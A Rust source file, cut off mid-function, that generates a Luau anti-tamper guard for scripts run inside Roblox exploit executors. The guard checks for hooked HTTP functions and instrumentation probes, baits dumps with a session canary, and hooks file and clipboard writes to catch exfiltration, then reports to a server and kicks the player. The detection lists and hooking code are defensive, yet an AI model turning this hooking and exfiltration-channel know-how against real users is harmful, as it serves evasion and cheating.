//! AntiExecutor: runtime integrity checks for instrumentation and executor HTTP
//! transport replacement.
//!
//! Executors are the delivery target, so API *presence* is never treated as a
//! tamper signal.  The emitted Luau baselines stable callable slots and only
//! fails closed when a slot changes, `isfunctionhooked` changes from a clean
//! baseline to hooked, or two independent self-instrumentation canaries diverge.
//! On a positive signal it first revokes/cleans owned execution, then schedules
//! a best-effort local kick and terminates the detecting path.
//!
//! With the HTTP guard, three tamper detections share that response: a Lua
//! compiler wrapper present before start, and file, clipboard or HTTP exits
//! carrying this session's canary, which the guard feeds through `loadstring`
//! as bait. They, and the transport and instrumentation checks' own triggers,
//! report numeric codes through the hosted loader's reporter bridge;
//! `docs/ENGINE-OPTIONS-CONTRACT.md` lists the codes and limits.

use luaris_ast::{parse, print, Transform};
use full_moon::ast::Ast;

use crate::rename::Rename;
use crate::rng::Rng;

pub const SKIP_PROXIFY_BEGIN: &str = "-- LUARIS_SKIP_PROXIFY_BEGIN";
pub const SKIP_PROXIFY_END: &str = "-- LUARIS_SKIP_PROXIFY_END";

/// Environment key under which the hosted loader wrapper publishes its
/// tamper reporter. Must match `server/src/routes/loaderCapsule.ts`; the flag
/// and detail codes the guard reports are named in `server/src/tamperTelemetry.ts`.
pub const TAMPER_REPORT_BRIDGE_KEY: &str = "_LRb9q";

#[derive(Clone, Copy, Debug, Default, Eq, PartialEq)]
pub enum AntiExecutorStrength {
    Low,
    Medium,
    #[default]
    High,
}

impl AntiExecutorStrength {
    fn instrumentation_interval(self, rng: &mut Rng) -> u64 {
        let (min, max) = match self {
            Self::High => (45, 75),
            Self::Medium => (90, 150),
            Self::Low => (180, 300),
        };
        min + rng.next() % (max - min + 1)
    }

    fn http_interval_tenths(self, rng: &mut Rng) -> u64 {
        let (min, max) = match self {
            Self::High => (7, 12),
            Self::Medium => (14, 24),
            Self::Low => (30, 50),
        };
        min + rng.next() % (max - min + 1)
    }
}

#[derive(Clone, Debug, Eq, PartialEq)]
pub struct AntiExecutorConfig {
    pub strength: AntiExecutorStrength,
    pub kick_reason: Option<String>,
    pub heartbeat: bool,
    pub compatibility_mode: bool,
    pub instrumentation_guard: bool,
    pub http_spy_guard: bool,
    /// Detect `loadstring` replaced by a Lua wrapper before start (fatal) and
    /// report other pre-start hooks. Requires `http_spy_guard`'s teardown.
    pub preboot_hook_guard: bool,
    /// Refuse and report file or clipboard writes carrying this session's
    /// canary. Requires `http_spy_guard`'s teardown.
    pub dump_guard: bool,
    /// Refuse and report HTTP requests carrying this session's canary, where
    /// hooking the transport cannot disturb other guards' baselines.
    pub http_exfil_guard: bool,
    pub cleanup_key: Option<String>,
    pub revocation_key: Option<String>,
    pub revocation_sink_key: Option<String>,
    pub omit_registry_name: Option<String>,
    /// Chunk-level local that receives a function stopping every monitor.
    /// The foreign-code handoff calls it before control leaves the build.
    pub retire_local: Option<String>,
}

impl Default for AntiExecutorConfig {
    fn default() -> Self {
        Self {
            strength: AntiExecutorStrength::High,
            kick_reason: None,
            heartbeat: false,
            compatibility_mode: false,
            instrumentation_guard: true,
            http_spy_guard: true,
            preboot_hook_guard: true,
            dump_guard: true,
            http_exfil_guard: true,
            cleanup_key: None,
            revocation_key: None,
            revocation_sink_key: None,
            omit_registry_name: None,
            retire_local: None,
        }
    }
}

#[derive(Clone, Debug)]
pub struct AntiExecutor {
    pub seed: u64,
    pub config: AntiExecutorConfig,
}

impl AntiExecutor {
    pub fn new(seed: u64) -> Self {
        Self {
            seed,
            config: AntiExecutorConfig::default(),
        }
    }

    pub fn with_config(seed: u64, config: AntiExecutorConfig) -> Self {
        Self { seed, config }
    }

    /// Render the randomized guard prelude. Exposed for structural/runtime
    /// parity tests and for wrappers that need to inspect the emitted policy.
    pub fn render_prelude(&self) -> Option<String> {
        if !self.config.instrumentation_guard && !self.config.http_spy_guard {
            return None;
        }

        let mut rng = Rng::new(self.seed ^ 0xA17E_E7EC_7000_0001);
        let instrumentation_interval = self.config.strength.instrumentation_interval(&mut rng);
        let http_interval_tenths = self.config.strength.http_interval_tenths(&mut rng);
        let reason = self
            .config
            .kick_reason
            .clone()
            .filter(|value| !value.is_empty())
            .unwrap_or_else(|| random_lowercase(&mut rng, 16));
        let metatable_lock = random_lowercase(&mut rng, 8);
        // The tamper detections reuse the HTTP guard's revocation and teardown.
        let preboot = self.config.http_spy_guard && self.config.preboot_hook_guard;
        let dump = self.config.http_spy_guard && self.config.dump_guard;
        let exfil = self.config.http_spy_guard && self.config.http_exfil_guard;

        let source = RUNTIME
            .replace(
                "@INSTRUMENTATION_GUARD@",
                lua_bool(self.config.instrumentation_guard),
            )
            .replace("@HTTP_SPY_GUARD@", lua_bool(self.config.http_spy_guard))
            .replace("@PREBOOT_HOOK_GUARD@", lua_bool(preboot))
            .replace("@DUMP_GUARD@", lua_bool(dump))
            .replace("@HTTP_EXFIL_GUARD@", lua_bool(exfil))
            // Every guard trigger reports, so the reporter is taken whenever the guard renders.
            .replace("@REPORT_BRIDGE_KEY@", &lua_string(TAMPER_REPORT_BRIDGE_KEY))
            .replace(
                "@COMPATIBILITY_MODE@",
                lua_bool(self.config.compatibility_mode),
            )
            .replace("@HEARTBEAT@", lua_bool(self.config.heartbeat))
            .replace(
                "@INSTRUMENTATION_INTERVAL@",
                &instrumentation_interval.to_string(),
            )
            .replace(
                "@HTTP_INTERVAL@",
                &format!(
                    "{}.{:01}",
                    http_interval_tenths / 10,
                    http_interval_tenths % 10
                ),
            )
            .replace("@KICK_REASON@", &lua_string(&reason))
            .replace("@METATABLE_LOCK@", &lua_string(&metatable_lock))
            .replace(
                "@CLEANUP_KEY@",
                &lua_string(self.config.cleanup_key.as_deref().unwrap_or("")),
            )
            .replace(
                "@REVOCATION_KEY@",
                &lua_string(self.config.revocation_key.as_deref().unwrap_or("")),
            )
            .replace(
                "@REVOCATION_SINK_KEY@",
                &lua_string(self.config.revocation_sink_key.as_deref().unwrap_or("")),
            )
            .replace(
                "@OMIT_REGISTRY_NAME@",
                &lua_string(self.config.omit_registry_name.as_deref().unwrap_or("")),
            )
            .replace(
                "@RETIRE_ASSIGN@",
                &self
                    .config
                    .retire_local
                    .as_deref()
                    .map(|name| format!("{name} = retire"))
                    .unwrap_or_default(),
            );

        // Rename the guard independently from customer code. Its `do` scope
        // makes all generated locals collision-proof while the seed makes the
        // emitted surface polymorphic across builds.
        let guard = parse(&source).unwrap_or_else(|errors| {
            panic!("luaris AntiExecutor generated invalid Luau: {errors:?}")
        });
        Some(print(
            &Rename {
                seed: self.seed ^ 0xA17E_E7EC,
            }
            .apply(guard),
        ))
    }
}

impl Default for AntiExecutor {
    fn default() -> Self {
        Self::new(0)
    }
}

impl Transform for AntiExecutor {
    fn name(&self) -> &'static str {
        "anti_executor"
    }

    fn apply(&self, ast: Ast) -> Ast {
        let Some(prelude) = self.render_prelude() else {
            return ast;
        };
        let (skip_begin, skip_end) = crate::proxify_locals::skip_proxify_markers();
        // Splice the validated guard ahead of the body rather than printing and
        // reparsing the whole tree. The SKIP_PROXIFY_END marker rides the
        // guard's final line so the statement-only splice keeps it; the guard is
        // separately parse-checked in render_prelude. update_positions renumbers
        // offsets exactly as a reparse would, keeping the offset-keyed proxify
        // and omit-restore passes byte-for-byte unaffected.
        // The retire slot is declared outside the guard's `do` scope (and
        // outside its rename) so the later handoff shell can reach it.
        let retire = self
            .config
            .retire_local
            .as_deref()
            .map(|name| format!("local {name}\n"))
            .unwrap_or_default();
        crate::util::prepend_chunk_prelude(
            ast,
            &format!(
                "{skip_begin}\n{retire}{}  {skip_end}\n",
                prelude.trim_end()
            ),
        )
        .update_positions()
    }
}

fn lua_bool(value: bool) -> &'static str {
    if value {
        "true"
    } else {
        "false"
    }
}

fn random_lowercase(rng: &mut Rng, len: usize) -> String {
    (0..len)
        .map(|_| (b'a' + (rng.next() % 26) as u8) as char)
        .collect()
}

/// Byte-exact Lua string literal. Fixed-width decimal escapes prevent a byte
/// escape from consuming an immediately following decimal digit.
fn lua_string(value: &str) -> String {
    let mut out = String::with_capacity(value.len() + 2);
    out.push('"');
    for byte in value.bytes() {
        match byte {
            b'"' => out.push_str("\\\""),
            b'\\' => out.push_str("\\\\"),
            0x20..=0x7e => out.push(byte as char),
            _ => out.push_str(&format!("\\{byte:03}")),
        }
    }
    out.push('"');
    out
}

// This is target-runtime Luau, not engine implementation. Rust owns policy,
// configuration, randomization, parsing, and composition; the emitted guard
// necessarily runs in the same Luau environment as the protected script.
const RUNTIME: &str = r###"
do
local CFG_INSTRUMENTATION = @INSTRUMENTATION_GUARD@
local CFG_HTTP = @HTTP_SPY_GUARD@
local CFG_COMPAT = @COMPATIBILITY_MODE@
local CFG_HEARTBEAT = @HEARTBEAT@
local CFG_HEARTBEAT_INTERVAL = @INSTRUMENTATION_INTERVAL@
local CFG_HTTP_INTERVAL = @HTTP_INTERVAL@
local CFG_REASON = @KICK_REASON@
local CFG_META_LOCK = @METATABLE_LOCK@
local CFG_CLEANUP_KEY = @CLEANUP_KEY@
local CFG_REVOCATION_KEY = @REVOCATION_KEY@
local CFG_REVOCATION_SINK_KEY = @REVOCATION_SINK_KEY@
local CFG_OMIT_REGISTRY = @OMIT_REGISTRY_NAME@
local CFG_PREBOOT = @PREBOOT_HOOK_GUARD@
local CFG_DUMP = @DUMP_GUARD@
local CFG_EXFIL = @HTTP_EXFIL_GUARD@
local CFG_REPORT_KEY = @REPORT_BRIDGE_KEY@

local RAWGET = rawget
local PCALL = pcall
local TYPE = type
local GETFENV = getfenv
local ERROR = error
local SETMETATABLE = setmetatable
local FLOOR = nil
local BYTE = nil
PCALL(function() FLOOR = math.floor end)
PCALL(function() BYTE = string.byte end)
local RAWSET = rawset
local NEXT = next
local TOSTRING = tostring
local GETMETATABLE = getmetatable
local FIND, SUB, GSUB, LOWER, UPPER, MATCH, FORMAT, REP = nil, nil, nil, nil, nil, nil, nil, nil
local CONCAT = nil
local CLOCK = nil
PCALL(function()
    FIND, SUB, GSUB, LOWER = string.find, string.sub, string.gsub, string.lower
    UPPER, MATCH, FORMAT, REP = string.upper, string.match, string.format, string.rep
end)
PCALL(function() CONCAT = table.concat end)
PCALL(function() CLOCK = os.clock end)

local triggered = false
local retired = false
local revocation_handled = false
local bridge = nil
local cleanup = nil
local revocation_sink = nil
local cleanup_sink = nil
local kick_fn = nil
local kick_player = nil
local task_value = nil
local task_cancel = nil
local task_defer = nil
local coroutine_value = nil
local coroutine_running = nil
local coroutine_status = nil
local coroutine_close = nil
local root_thread = nil
local owned_threads = {}
local bridge_envs = {}
local http_refs = {}
local http_env = nil
local getgenv_fn = nil
local getgenv_stable = false
local hook_probe = nil
local http_game = nil
local http_spawn = nil
local http_wait = nil

PCALL(function() task_value = task end)
PCALL(function() task_cancel = task_value and task_value.cancel end)
PCALL(function() task_defer = task_value and task_value.defer end)
PCALL(function() coroutine_value = coroutine end)
PCALL(function() coroutine_running = coroutine_value and coroutine_value.running end)
PCALL(function() coroutine_status = coroutine_value and coroutine_value.status end)
PCALL(function() coroutine_close = coroutine_value and coroutine_value.close end)
if TYPE(coroutine_running) == "function" then
    PCALL(function() root_thread = coroutine_running() end)
end

PCALL(function() getgenv_fn = getgenv end)
if TYPE(getgenv_fn) == "function" then
    local ok_a, env_a = PCALL(getgenv_fn)
    local ok_b, env_b = PCALL(getgenv_fn)
    if ok_a and ok_b and TYPE(env_a) == "table" and env_a == env_b then
        http_env = env_a
        getgenv_stable = true
    end
end

local script_env = nil
local script_env_zero = nil
PCALL(function() script_env = GETFENV() end)
PCALL(function() script_env_zero = GETFENV(0) end)
if TYPE(script_env) ~= "table" then script_env = nil end
if TYPE(script_env_zero) ~= "table" then script_env_zero = nil end
if TYPE(http_env) ~= "table" then http_env = script_env or script_env_zero end

local function add_bridge_env(env)
    if TYPE(env) ~= "table" then return end
    for i = 1, #bridge_envs do
        if bridge_envs[i] == env then return end
    end
    bridge_envs[#bridge_envs + 1] = env
end
add_bridge_env(script_env)
add_bridge_env(script_env_zero)
add_bridge_env(http_env)
add_bridge_env(_G)

local function take_bridge(key, except)
    if key == "" then return nil end
    local found = nil
    for i = 1, #bridge_envs do
        local current = nil
        PCALL(function()
            current = bridge_envs[i][key]
            bridge_envs[i][key] = nil
        end)
        if found == nil and TYPE(current) == "function" and current ~= except then
            found = current
        end
    end
    return found
end

if CFG_REVOCATION_KEY ~= "" then
    bridge = take_bridge(CFG_REVOCATION_KEY, nil)
    if CFG_REVOCATION_SINK_KEY ~= "" then
        revocation_sink = function(candidate)
            if TYPE(candidate) == "function" then bridge = candidate end
            take_bridge(CFG_REVOCATION_SINK_KEY, revocation_sink)
        end
        for i = 1, #bridge_envs do
            PCALL(function() bridge_envs[i][CFG_REVOCATION_SINK_KEY] = revocation_sink end)
        end
    end
end

if CFG_CLEANUP_KEY ~= "" then
    cleanup_sink = function(candidate)
        if TYPE(candidate) == "function" and cleanup == nil then cleanup = candidate end
        take_bridge(CFG_CLEANUP_KEY, cleanup_sink)
    end
    for i = 1, #bridge_envs do
        PCALL(function() bridge_envs[i][CFG_CLEANUP_KEY] = cleanup_sink end)
    end
end

local function stop_thread(thread)
    if TYPE(thread) ~= "thread" then return false end
    local current = nil
    if TYPE(coroutine_running) == "function" then
        PCALL(function() current = coroutine_running() end)
    end
    if thread == current then return false end
    local ok, status = false, nil
    if TYPE(coroutine_status) == "function" then
        ok, status = PCALL(coroutine_status, thread)
    end
    if not ok then return false end
    if status == "dead" then return true end
    if status ~= "suspended" then return false end
    if TYPE(task_cancel) == "function" then PCALL(task_cancel, thread) end
    ok, status = PCALL(coroutine_status, thread)
    if ok and status == "dead" then return true end
    if ok and status == "suspended" and TYPE(coroutine_close) == "function" then
        PCALL(coroutine_close, thread)
        ok, status = PCALL(coroutine_status, thread)
    end
    return ok and status == "dead"
end

local game_value = nil
PCALL(function() game_value = game end)
if game_value then
    local ok, players = PCALL(function() return game_value:GetService("Players") end)
    if ok and players then
        PCALL(function() kick_player = players.LocalPlayer end)
        if kick_player then PCALL(function() kick_fn = kick_player.Kick end) end
    end
end

local function read_slot(container, key)
    local ok, value = PCALL(function() return container[key] end)
    if ok then return value end
    return nil
end

-- Records hold container, key, baseline, probe flag, initial hook state, slot name.
local function remember(container, key, use_hook_probe, prefix)
    local current = read_slot(container, key)
    local repeated = read_slot(container, key)
    if TYPE(current) == "function" and current == repeated then
        local name = key
        if prefix then name = prefix .. "." .. key end
        http_refs[#http_refs + 1] = {container, key, current, use_hook_probe, nil, name}
    end
end

local function remember_value(container, key, value)
    local first = read_slot(container, key)
    local second = read_slot(container, key)
    if value ~= nil and first == value and second == value then
        http_refs[#http_refs + 1] = {container, key, value, false, nil, key}
    end
end

if CFG_HTTP then
    http_game = game_value
    for i = 1, #bridge_envs do
        local env = bridge_envs[i]
        remember(env, "request", true)
        remember(env, "http_request", true)
        remember(env, "httprequest", true)
        remember(env, "getgenv", true)

        local nested = read_slot(env, "syn")
        if nested ~= nil then
            remember_value(env, "syn", nested)
            remember(nested, "request", true, "syn")
        end
        nested = read_slot(env, "http")
        if nested ~= nil then
            remember_value(env, "http", nested)
            remember(nested, "request", true, "http")
        end

        local env_game = read_slot(env, "game")
        if env_game ~= nil then
            remember_value(env, "game", env_game)
            if not http_game then http_game = env_game end
            remember(env_game, "HttpGet", true, "game")
            remember(env_game, "HttpGetAsync", true, "game")
            remember(env_game, "HttpPost", true, "game")
            remember(env_game, "HttpPostAsync", true, "game")
        end

        if not CFG_COMPAT then
            remember(env, "isfunctionhooked", false)
            if not hook_probe then
                local first = read_slot(env, "isfunctionhooked")
                local second = read_slot(env, "isfunctionhooked")
                if TYPE(first) == "function" and first == second then hook_probe = first end
            end
        end
    end

    if http_game then
        remember(http_game, "HttpGet", true, "game")
        remember(http_game, "HttpGetAsync", true, "game")
        remember(http_game, "HttpPost", true, "game")
        remember(http_game, "HttpPostAsync", true, "game")
    end
    -- The shared __namecall hook also handles non-HTTP customer features.
    -- Its mutation alone cannot establish HTTP transport tampering.
    -- Executors install and wrap their own transport functions before customer
    -- code starts. Some correctly report those functions as already hooked.
    -- Preserve that initial state as part of the transport baseline: only a
    -- later clean-to-hooked transition is evidence of post-start tampering.
    if TYPE(hook_probe) == "function" then
        for i = 1, #http_refs do
            local record = http_refs[i]
            if record[4] then
                local ok, hooked = PCALL(hook_probe, record[3])
                if ok and TYPE(hooked) == "boolean" then record[5] = hooked end
            end
        end
    end
end

local tamper_reporter = take_bridge(CFG_REPORT_KEY, nil)
local report_create, report_resume = nil, nil
PCALL(function() report_create, report_resume = coroutine_value.create, coroutine_value.resume end)
local reported_hard = false
local reported_soft = false

-- At most one hard call per session, and one soft call only before it. Each
-- runs on its own thread, so a callee that yields cannot delay the caller.
local function report(code, kind, detail, hard)
    if TYPE(tamper_reporter) ~= "function" or reported_hard then return end
    if hard then
        reported_hard = true
    elseif reported_soft then
        return
    else
        reported_soft = true
    end
    local made, thread = PCALL(report_create, tamper_reporter)
    if made and TYPE(thread) == "thread" and TYPE(report_resume) == "function" then
        PCALL(report_resume, thread, code, kind, detail, not hard)
    else
        PCALL(tamper_reporter, code, kind, detail, not hard)
    end
end

-- Checks return through this, so the change is sent before their callers act on it.
local function tripped(code, kind, detail)
    report(code, kind, detail, true)
    return true
end

local function http_changed()
    if not CFG_HTTP then return false end
    if getgenv_stable and TYPE(getgenv_fn) == "function" then
        local ok, current_env = PCALL(getgenv_fn)
        if not ok or current_env ~= http_env then return tripped(4, 12, "getgenv()") end
    end
    for i = 1, #http_refs do
        local record = http_refs[i]
        local current = read_slot(record[1], record[2])
        if current ~= record[3] then return tripped(4, 12, record[6]) end
        if not CFG_COMPAT and hook_probe and record[4] then
            local ok, hooked = PCALL(hook_probe, current)
            if ok and hooked == true and record[5] == false then return tripped(4, 13, record[6]) end
        end
    end
    return false
end

local bait = nil
local bait_env = nil
local bait_is_c = nil
local iscclosure_fn = nil
local getconstants_fn = nil
local bait_hash = nil
if CFG_INSTRUMENTATION then
    bait = function() return 1 end
    PCALL(function() bait_env = GETFENV(bait) end)
    if not CFG_COMPAT then
        iscclosure_fn = RAWGET(_G, "iscclosure")
        local debug_value = nil
        PCALL(function() debug_value = debug end)
        if debug_value then getconstants_fn = RAWGET(debug_value, "getconstants") end
    end
    if TYPE(iscclosure_fn) == "function" then
        PCALL(function() bait_is_c = iscclosure_fn(bait) end)
    end
    if TYPE(getconstants_fn) == "function" and TYPE(FLOOR) == "function" and TYPE(BYTE) == "function" then
        local ok, constants = PCALL(getconstants_fn, bait)
        if ok and TYPE(constants) == "table" then
            local hash = 0
            for i = 1, #constants do
                local value = constants[i]
                if TYPE(value) == "number" then
                    hash = (hash * 31 + FLOOR(value)) % 4294967291
                elseif TYPE(value) == "string" then
                    for n = 1, #value do hash = (hash * 31 + BYTE(value, n)) % 4294967291 end
                end
            end
            bait_hash = hash
        end
    end
end

local function instrumentation_changed()
    if not CFG_INSTRUMENTATION then return false end
    local score, names = 0, nil
    local function diverged(name)
        score = score + 1
        if names then names = names .. "," .. name else names = name end
    end
    local ok, current = PCALL(GETFENV, bait)
    if ok and bait_env and current ~= bait_env then diverged("getfenv") end
    if TYPE(iscclosure_fn) == "function" and bait_is_c ~= nil then
        ok, current = PCALL(iscclosure_fn, bait)
        if ok and current ~= bait_is_c then diverged("iscclosure") end
    end
    if TYPE(getconstants_fn) == "function" and bait_hash ~= nil and TYPE(FLOOR) == "function" and TYPE(BYTE) == "function" then
        local constants = nil
        ok, constants = PCALL(getconstants_fn, bait)
        if ok and TYPE(constants) == "table" then
            local hash = 0
            for i = 1, #constants do
                local value = constants[i]
                if TYPE(value) == "number" then
                    hash = (hash * 31 + FLOOR(value)) % 4294967291
                elseif TYPE(value) == "string" then
                    for n = 1, #value do hash = (hash * 31 + BYTE(value, n)) % 4294967291 end
                end
            end
            if hash ~= bait_hash then diverged("getconstants") end
        end
    end
    ok, current = PCALL(bait)
    if ok and current ~= 1 then diverged("call") end
    if score < 2 then return false end
    return tripped(5, 14, names)
end

local function trigger()
    -- A VM revoker has already latched every protected entry point and owns
    -- the deferred Kick.  Repeated monitor paths must finish cleanly instead
    -- of falling through to the native error after the VM has been revoked.
    if triggered and revocation_handled then return end
    local first_trigger = not triggered
    triggered = true
    if first_trigger then
        local finish_pcall = PCALL
        local finish_error = ERROR
        local finish_reason = CFG_REASON
        local finish_kick = kick_fn
        local finish_player = kick_player
        local finish_defer = task_defer
        local bridge_handled = false
        local teardown_done = false

        local function owned_teardown()
            if teardown_done then return true end
            teardown_done = true
            stop_thread(root_thread)
            for i = 1, #owned_threads do
                stop_thread(owned_threads[i])
                owned_threads[i] = nil
            end
            owned_threads = {}
            if CFG_REVOCATION_KEY ~= "" then take_bridge(CFG_REVOCATION_KEY, bridge) end
            if CFG_REVOCATION_SINK_KEY ~= "" then take_bridge(CFG_REVOCATION_SINK_KEY, revocation_sink) end
            if CFG_CLEANUP_KEY ~= "" then
                local captured = take_bridge(CFG_CLEANUP_KEY, cleanup_sink)
                if TYPE(cleanup) ~= "function" and TYPE(captured) == "function" then cleanup = captured end
            end
            if CFG_OMIT_REGISTRY ~= "" then take_bridge(CFG_OMIT_REGISTRY, nil) end

            for i = 1, #http_refs do
                local record = http_refs[i]
                record[1], record[2], record[3], record[4], record[5], record[6] = nil, nil, nil, nil, nil, nil
            end
            http_refs = {}
            hook_probe = nil
            http_game = nil
            http_spawn = nil
            http_wait = nil
            getgenv_fn = nil
            root_thread = nil
            task_cancel = nil
            task_defer = nil
            coroutine_value = nil
            coroutine_running = nil
            coroutine_status = nil
            coroutine_close = nil
            http_env = nil
            script_env = nil
            script_env_zero = nil
            bridge_envs = {}
            revocation_sink = nil
            cleanup_sink = nil
            bait = nil
            bait_env = nil
            bait_hash = nil
            iscclosure_fn = nil
            getconstants_fn = nil
            if TYPE(cleanup) == "function" then finish_pcall(cleanup) end
            cleanup = nil
            return true
        end

        if TYPE(bridge) ~= "function" then bridge = function() end end
        kick_fn = nil
        kick_player = nil
        local ok, handled = finish_pcall(
            bridge,
            owned_teardown,
            finish_defer,
            finish_kick,
            finish_player,
            finish_reason
        )
        if ok and handled == true then
            bridge_handled = true
            revocation_handled = true
        end
        finish_pcall(owned_teardown)
        bridge = nil
        if not bridge_handled and TYPE(finish_defer) == "function" and TYPE(finish_kick) == "function" and finish_player then
            finish_pcall(finish_defer, finish_kick, finish_player, finish_reason)
        end
        finish_kick = nil
        finish_player = nil
        finish_defer = nil
        if bridge_handled then return end
        finish_error(finish_reason, 0)
    end
    if revocation_handled then return end
    ERROR(CFG_REASON, 0)
end

local function changed()
    if http_changed() then return true end
    return instrumentation_changed()
end

local tamper_on = false
if (CFG_PREBOOT or CFG_DUMP or CFG_EXFIL) and getgenv_stable and game_value
    and TYPE(FIND) == "function" and TYPE(SUB) == "function" and TYPE(GSUB) == "function"
    and TYPE(CONCAT) == "function" and TYPE(BYTE) == "function" and TYPE(FLOOR) == "function" then
    local ok, studio = PCALL(function() return game_value:GetService("RunService"):IsStudio() end)
    tamper_on = ok and studio == false
end

if tamper_on then
    local needles = {}
    local TAIL = 160
    local WINDOW = 25
    local secret = nil

    local function carries(text)
        if TYPE(text) ~= "string" then return false end
        for i = 1, #needles do
            if FIND(text, needles[i], 1, true) then return true end
        end
        return false
    end

    local function flag(code, kind, detail, hard)
        detail = TOSTRING(detail or "")
        if carries(detail) then detail = "?" end
        if #detail > 120 then detail = SUB(detail, 1, 120) end
        report(code, kind, detail, hard)
        if hard then trigger() end
    end

    local function now()
        local value = 0
        if TYPE(CLOCK) == "function" then PCALL(function() value = CLOCK() end) end
        return value
    end

    local function lua_origin(fn)
        if CFG_COMPAT then return false end
        local dump_fn, dbg = nil, nil
        PCALL(function() dump_fn = string.dump end)
        PCALL(function() dbg = debug end)
        if TYPE(dump_fn) == "function" then
            local ok, bytes = PCALL(dump_fn, fn)
            if ok and TYPE(bytes) == "string" then return true end
        end
        if TYPE(dbg) == "table" then
            local getinfo = RAWGET(dbg, "getinfo")
            if TYPE(getinfo) == "function" then
                local ok, info = PCALL(getinfo, fn, "S")
                if ok and TYPE(info) == "table" then
                    local what, source = info.what, info.source
                    if what == "Lua" or what == "main" or (what ~= "C" and TYPE(source) == "string"
                        and source ~= "" and source ~= "[C]" and source ~= "=[C]") then
                        return true
                    end
                end
            end
            local info_fn = RAWGET(dbg, "info")
            if TYPE(info_fn) == "function" then
                local ok, source, line = PCALL(info_fn, fn, "sl")
                if ok and ((TYPE(line) == "number" and line >= 0) or (TYPE(line) ~= "number"
                    and TYPE(source) == "string" and source ~= "" and source ~= "[C]" and source ~= "=[C]")) then
                    return true
                end
            end
        end
        local iscc = read_slot(http_env, "iscclosure")
        if TYPE(iscc) ~= "function" then iscc = read_slot(_G, "iscclosure") end
        if TYPE(iscc) == "function" then
            local ok, native = PCALL(iscc, fn)
            if ok and native == false then return true end
        end
        return false
    end

    local function preboot_scan()
        local compiler, compiler_name = read_slot(http_env, "loadstring"), "loadstring"
        if TYPE(compiler) ~= "function" then compiler, compiler_name = read_slot(http_env, "load"), "load" end
        if TYPE(compiler) == "function" and lua_origin(compiler) then
            flag(1, 1, compiler_name, true)
            return
        end
        local hooked_probe = read_slot(http_env, "isfunctionhooked")
        local origin_probe = read_slot(http_env, "isexecutorclosure")
        local hooked, foreign = {}, {}
        local function consider(name, fn, check_origin)
            if TYPE(fn) ~= "function" then return end
            if TYPE(hooked_probe) == "function" then
                local ok, value = PCALL(hooked_probe, fn)
                if ok and value == true then
                    hooked[#hooked + 1] = name
                    return
                end
            end
            if check_origin and TYPE(origin_probe) == "function" then
                local ok, value = PCALL(origin_probe, fn)
                if ok and value == false then foreign[#foreign + 1] = name end
            end
        end
        consider("loadstring", read_slot(http_env, "loadstring"), true)
        consider("load", read_slot(http_env, "load"), true)
        consider("writefile", read_slot(http_env, "writefile"), false)
        consider("appendfile", read_slot(http_env, "appendfile"), false)
        consider("request", read_slot(http_env, "request"), false)
        consider("http_request", read_slot(http_env, "http_request"), false)
        local nested = read_slot(http_env, "syn")
        if TYPE(nested) == "table" then consider("syn.request", read_slot(nested, "request"), false) end
        nested = read_slot(http_env, "http")
        if TYPE(nested) == "table" then consider("http.request", read_slot(nested, "request"), false) end
        if #hooked > 0 then
            flag(1, 1, CONCAT(hooked, ","), false)
        elseif #foreign > 0 then
            flag(1, 9, CONCAT(foreign, ","), false)
        end
    end

    local function base64(text)
        local alphabet = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/"
        local out = {}
        for i = 1, #text, 3 do
            local a, b, c = BYTE(text, i, i + 2)
            local n = a * 65536 + (b or 0) * 256 + (c or 0)
            for shift = 3, 0, -1 do
                local index = FLOOR(n / 64 ^ shift) % 64 + 1
                out[#out + 1] = SUB(alphabet, index, index)
            end
        end
        return CONCAT(out)
    end

    local function make_secret()
        local alphabet = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789"
        local entropy = TOSTRING({})
        PCALL(function() entropy = entropy .. game_value:GetService("HttpService"):GenerateGUID(false) end)
        PCALL(function() entropy = entropy .. TOSTRING(now()) end)
        local generator = nil
        PCALL(function() generator = Random.new() end)
        local state = 0
        for i = 1, #entropy do state = (state * 131 + BYTE(entropy, i)) % 2147483647 end
        local out = {}
        for i = 1, 24 do
            local extra = 0
            if generator then
                local ok, value = PCALL(function() return generator:NextInteger(0, 61) end)
                if ok and TYPE(value) == "number" then extra = value end
            end
            state = (state * 48271 + BYTE(entropy, (i * 7) % #entropy + 1) + extra + i) % 2147483647
            local index = (state + extra) % 62 + 1
            out[i] = SUB(alphabet, index, index)
        end
        return CONCAT(out)
    end

    local function build_needles(token)
        local list = {}
        local function add(value)
            if TYPE(value) ~= "string" or #value < 16 then return end
            for i = 1, #list do
                if list[i] == value then return end
            end
            list[#list + 1] = value
        end
        add(token)
        for offset = 0, 2 do
            local encoded = base64(REP("\0", offset) .. token)
            local first = FLOOR((offset + 2) / 3)
            local last = FLOOR((offset + #token) / 3) - 1
            local core = SUB(encoded, 4 * first + 1, 4 * (last + 1))
            add(core)
            add((GSUB((GSUB(core, "%+", "-")), "/", "_")))
        end
        local hex = GSUB(token, ".", function(ch) return FORMAT("%02x", BYTE(ch)) end)
        add(hex)
        add(UPPER(hex))
        add((GSUB(token, ".", function(ch) return FORMAT("%%%02x", BYTE(ch)) end)))
        add((GSUB(token, ".", function(ch) return FORMAT("%%%02X", BYTE(ch)) end)))
        local bytes = {}
        for i = 1, #token do bytes[i] = BYTE(token, i) end
        add(CONCAT(bytes, ","))
        add(CONCAT(bytes, ", "))
        add("\\" .. CONCAT(bytes, "\\"))
        return list
    end

    local function native_wrap(fn)
        local wrap = read_slot(http_env, "newcclosure")
        if TYPE(wrap) == "function" then
            local ok, wrapped = PCALL(wrap, fn)
            if ok and TYPE(wrapped) == "function" then return wrapped end
        end
        return fn
    end

    local function replace_slot(container, key, make)
        if TYPE(container) ~= "table" then return end
        local ok, current = PCALL(RAWGET, container, key)
        if not ok or TYPE(current) ~= "function" then return end
        PCALL(RAWSET, container, key, native_wrap(make(current)))
    end

    local file_tails, tail_count, blocked_paths = {}, 0, {}
    local function remember_tail(path, joined)
        if file_tails[path] == nil then
            tail_count = tail_count + 1
            if tail_count > 256 then
                file_tails = {}
                tail_count = 1
            end
        end
        file_tails[path] = SUB(joined, -TAIL)
    end

    local function guard_clipboard(container, key, label)
        replace_slot(container, key, function(original)
            return function(data, ...)
                if TYPE(data) == "string" and carries(data) then
                    flag(2, 4, label, true)
                    return nil
                end
                return original(data, ...)
            end
        end)
    end

    local function install_file_sinks(container)
        replace_slot(container, "writefile", function(original)
            return function(path, data, ...)
                if TYPE(data) == "string" then
